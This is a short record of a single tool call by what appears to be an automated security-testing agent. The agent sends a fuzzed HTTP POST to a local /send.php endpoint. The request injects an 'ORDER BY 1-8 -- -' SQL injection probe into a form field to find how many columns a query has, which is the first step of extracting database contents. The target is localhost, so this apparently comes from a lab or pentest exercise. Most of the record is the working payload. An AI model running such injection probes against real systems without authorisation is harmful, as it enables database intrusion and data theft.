# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"修正 ORDER BY 探列探针（FuzzTag 需多包展开且 max-requests 足够）","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":0,"max-requests":20,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nname={{int(1-8)}}\u0026fullname=1 ORDER BY {{int(1-8)}}-- -\u0026email=e@t.com\u0026phone=1\u0026subject=s","redirect-times":0,"timeout":15},"identifier":"order_by_probe_fixed"}
```

